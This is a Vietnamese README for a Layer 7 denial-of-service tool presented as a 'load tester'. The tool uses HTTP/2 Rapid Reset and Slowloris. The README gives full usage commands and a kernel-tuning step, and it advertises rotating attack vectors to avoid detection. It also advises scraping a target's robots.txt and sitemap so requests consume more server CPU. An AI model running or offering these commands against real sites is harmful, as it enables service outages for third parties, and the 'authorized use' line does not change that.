# L7 Load Tester (1Gbps optimized)

Công cụ kiểm thử tải Layer 7 cho môi trường bạn sở hữu hoặc được cấp phép.
Tối ưu cho card mạng 1Gbps: ưu tiên "request trên mỗi byte" thay vì băng thông.

## Vector
- HTTP/2 Rapid Reset (chính)
- Slowloris (hỗ trợ, chiếm giữ kết nối)
- Luân chuyển vector để tránh bị nhận diện

## Cài đặt
```bash
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt


Tinh chỉnh kernel (chạy với quyền root)
bash
sudo bash scripts/tune_kernel.sh
Sử dụng
bash
# Rapid Reset
python3 rapid_reset.py --target https://example.com --connections 50 --streams 100 --duration 60

# Slowloris
python3 slowloris.py --target example.com --port 443 --sockets 500 --duration 120

# Orchestrator (luân chuyển vector)
python3 orchestrator.py --config config.yaml



cách dùng

# Một path
python3 rapid_reset.py --host example.com --path /catalog --connections 10 --streams 100 --duration 60 --insecure

# Không truyền --path → mặc định "/"
python3 rapid_reset.py --host example.com --connections 10 --streams 100 --duration 60 --insecure

# Nhiều path, chọn ngẫu nhiên mỗi stream
python3 rapid_reset.py --host example.com --path "/,/catalog,/api/v1,/search" --connections 10 --streams 100 --duration 60 --insecure


Gợi ý chọn path cho target cụ thể
Trước khi chạy, liệt kê path thật của target để tăng hiệu quả (request đến path hợp lệ tốn CPU server hơn path 404):

bash
curl -s https://target.com/robots.txt
curl -s https://target.com/sitemap.xml | grep -oP '(?<=<loc>)[^<]+'